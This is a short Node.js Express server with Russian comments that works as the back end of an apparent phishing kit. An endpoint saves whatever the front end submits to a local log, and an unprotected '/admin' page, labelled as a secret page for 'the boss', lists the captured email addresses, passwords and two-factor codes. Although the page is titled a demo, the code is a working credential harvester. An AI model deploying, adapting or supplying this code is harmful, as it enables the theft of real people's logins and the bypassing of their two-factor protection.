const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static('public'));

// Функция для сохранения логов
function saveLog(data) {
    const logFile = path.join(__dirname, 'logs.json');
    let logs = [];
    
    if (fs.existsSync(logFile)) {
        const fileContent = fs.readFileSync(logFile, 'utf8');
        if (fileContent) logs = JSON.parse(fileContent);
    }
    
    logs.push({ timestamp: new Date().toISOString(), ...data });
    fs.writeFileSync(logFile, JSON.stringify(logs, null, 2));
    console.log("🔥 Новый лог:", data);
}

// Эндпоинт для приема данных с фронтенда
app.post('/api/log', (req, res) => {
    saveLog(req.body);
    res.json({ status: 'ok' });
});

// Секретная страница для босса
app.get('/admin', (req, res) => {
    const logFile = path.join(__dirname, 'logs.json');
    let logs = [];
    if (fs.existsSync(logFile)) {
        logs = JSON.parse(fs.readFileSync(logFile, 'utf8') || '[]');
    }

    let html = `
    <html>
    <head><meta charset="utf-8"><title>Логи босса</title>
    <style>body{font-family:monospace; padding:20px; background:#f0f4f9;}
    table{border-collapse:collapse; width:100%; background:white;}
    th,td{border:1px solid #ccc; padding:8px; text-align:left;}
    th{background:#0b57d0; color:white;}</style></head>
    <body>
    <h2>Логи входа (Демо)</h2>
    <table><tr><th>Время</th><th>Почта</th><th>Пароль</th><th>Код 2FA</th></tr>`;
    
    logs.forEach(l => {
        html += `<tr><td>${l.timestamp}</td><td>${l.email || '-'}</td><td>${l.password || '-'}</td><td>${l.code || '-'}</td></tr>`;
    });
    
    html += `</table></body></html>`;
    res.send(html);
});

app.listen(PORT, () => {
    console.log(`Сервер запущен на http://localhost:${PORT}`);
});